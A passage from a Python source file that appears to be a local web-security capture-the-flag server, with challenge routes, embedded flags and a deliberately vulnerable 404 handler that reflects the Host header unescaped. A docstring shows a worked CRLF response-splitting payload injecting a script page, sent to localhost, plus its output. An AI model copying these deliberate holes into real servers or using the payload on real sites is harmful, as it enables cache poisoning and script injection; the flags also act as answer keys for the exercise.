    Utilisateur connecté :
    {user}
    """

        self.send_html(content)

    def demo1_send(self):
        user = self.get_user()
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode()

        params = parse_qs(body)

        msg = params.get("message", [""])[0]

        messages.append((user, msg))

        self.content_length = 0
        self.send_response(302)
        self.send_header("Location", "/demo1/messages")
        self.end_headers()

    def do_GET(self):
        path = urlparse(self.path).path
        if self.request_version == "HTTP/0.9":
            self.send_html(HTML_HTTP0_9)
        elif path == "/flag1":
            self.send_html(HTML_FLAG1)
        elif path == "/challenge1":
            self.challenge1()
        elif path == "/challenge2":
            self.challenge2()
        elif path == "/challenge3":
            self.challenge3()
        elif path == "/challenge5":
            self.challenge5()
        elif path == "/challenge5.3":
            self.send_html(HTML_CHALLENGE5_LOGIN)
        elif path == "/challenge6":
            self.send_html(HTML_CHALLENGE6)
        elif path == "/challenge6/home":
            self.challenge6_home()
        elif path == "/challenge7":
            self.challenge7()
        elif path == "/challenge10":
            self.send_html(HTML_CHALLENGE8)
        elif path == "/challenge10/dashboard":
            self.challenge8_dashboard()
        elif path == "/challenge10/logout":
            self.challenge8_logout()
        elif path == "/challenge10/reset":
            self.send_html(HTML_CHALLENGE8_RESET)
        elif path == "/proxy-interface":
            self.send_html(HTML_PROXY_INTERFACE)
        elif path == "/csrf_cache_deception.html":
            self.send_html(HTML_CSRF_CACHE_DECEPTION)
        elif path.startswith("/challenge"):
            self.send_html(f"<html><head></head><body><h1>{references.get(path[10:], 'NOT A FLAG')}</h1></body></html>")
        elif path == "/demo1":
            self.demo1()
        elif path == "/demo1/messages":
            self.demo1_messages()
        else:
            HOST = self.set_HOST()
            page = attack_cache(path)
            if "<script>" in page and "<script>" not in HOST:
                self.send_html(page.replace('Welcome on', 'Welcome on FLAG{W3B_C4CHe_POIS0NN1nG}'))
            else:
                self.send_html(page)
            # self.send_error(404, "Challenge not found")

    def set_HOST(self, path: str = None) -> str:
        global HOST
        HOST = unquote(self.headers.get("Host", "localhost"))
        if path:
            POST_404_PATH[path] = HOST
        return HOST        

    def do_POST(self):
        path = urlparse(self.path).path
        if path == "/challenge5.1":
            self.challenge5_1_post()
        elif path == "/challenge5.2":
            self.challenge5_2_post()
        elif path == "/challenge5.3":
            self.challenge5_3_post()
        elif path == "/challenge6/login":
            self.challenge6_login()
        elif path == "/challenge7":
            self.challenge7_post()
        elif path == "/challenge10/register":
            self.challenge8_register()
        elif path == "/challenge10/login":
            self.challenge8_login()
        elif path == "/challenge10/reset":
            self.challenge8_reset_password()
        elif path == "/demo1/login":
            self.demo1_login()
        elif path == "/demo1/send":
            self.demo1_send()
        else:
            flag = b''
            HOST = POST_404_PATH.get(path)
            if HOST is None:
                HOST = self.set_HOST(path)
            elif "<script>" in HOST:
                flag = b' FLAG{INJ3CtION_H11P}'
            
            content = b'404 Page not Found' + flag
            self.content_length = len(content)

            self.send_response(404)
            self.send_header('Host', HOST)
            self.end_headers()
            self.wfile.write(content)
            # self.send_error(404)

        r"""
        >>> payload
        'Connection%3A%20close%0D%0AContent-Type%3A%20text/html%3Bcharset%3Dutf-8%0D%0AContent-Length%3A%20441%0D%0A%0D%0A%3C%21DOCTYPE%20HTML%3E%0A%3Chtml%20lang%3D%22en%22%3E%0A%20%20%20%20%3Chead%3E%0A%20%20%20%20%20%20%20%20%3Cmeta%20charset%3D%22utf-8%22%3E%0A%20%20%20%20%20%20%20%20%3Cstyle%20type%3D%22text/css%22%3E%0A%20%20%20%20%20%20%20%20%20%20%20%20%3Aroot%20%7B%0A%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20color-scheme%3A%20light%20dark%3B%0A%20%20%20%20%20%20%20%20%20%20%20%20%7D%0A%20%20%20%20%20%20%20%20%3C/style%3E%0A%20%20%20%20%20%20%20%20%3Ctitle%3EInfected%20page%3C/title%3E%0A%20%20%20%20%3C/head%3E%0A%20%20%20%20%3Cbody%3E%0A%20%20%20%20%20%20%20%20%3Ch1%3EInfected%20page%3C/h1%3E%0A%20%20%20%20%20%20%20%20%3Cscript%3Ealert%28%22Infected%20page%22%29%3C/script%3E%0A%20%20%20%20%20%20%20%20%3Cp%3EInfected%20by%20bad%20hacker%3C/p%3E%0A%20%20%20%20%20%20%20%20%3Cp%3EBlackhat%20is%20your%20nightmare%3C/p%3E%0A%20%20%20%20%3C/body%3E%0A%3C/html%3E%0A'
        >>> s = socket()
        >>> s.connect(("127.0.0.1", 8080))
        >>> s.sendall(b'POST / HTTP/1.0\r\nHost: test%0D%0A' + payload.encode() + b'%0D%0A%0D%0AHTTP/1.0 200 OK\r\n\r\n')
        >>> s.recv(4096)
        b'HTTP/1.0 404 Not Found\r\nServer: BaseHTTP/0.6 Python/3.14.2\r\nDate: Fri, 04 Sep 2026 06:06:39 GMT\r\nHost: test\r\nConnection: close\r\nContent-Type: text/html;charset=utf-8\r\nContent-Length: 423\r\n\r\n<!DOCTYPE HTML>\n<html lang="en">\n    <head>\n        <meta charset="utf-8">\n        <style type="text/css">\n            :root {\n                color-scheme: light dark;\n            }\n        </style>\n        <title>Infected page</title>\n    </head>\n    <body>\n        <h1>Infected page</h1>\n        <script>alert("Infected page")</script>\n        <p>Infected by bad hacker</p>\n        <p>Blackhat is your nightmare</p>\n    </body>\n</html>\n\r\n\r\nHTTP/1.0 200 OK\r\n\r\n404 Page not Found'
        >>> s.close()
        """

    def do_FLAG(self):
        path = urlparse(self.path).path
        if path == "/challenge4":
            self.challenge4()
        else:
            self.content_length = None
            self.send_error(404, "Challenge not found")


class ThreadingHTTPServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


if __name__ == "__main__":
    setattr(Handler, "do_GET", Handler.do_GET)
    setattr(Handler, "do_FLAG", Handler.do_FLAG)
    setattr(Handler, "do_POST", Handler.do_POST)
    # server = socketserver.TCPServer(("localhost", 8080), Handler)
    server = ThreadingHTTPServer(("localhost", 8080), Handler)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        server.server_close()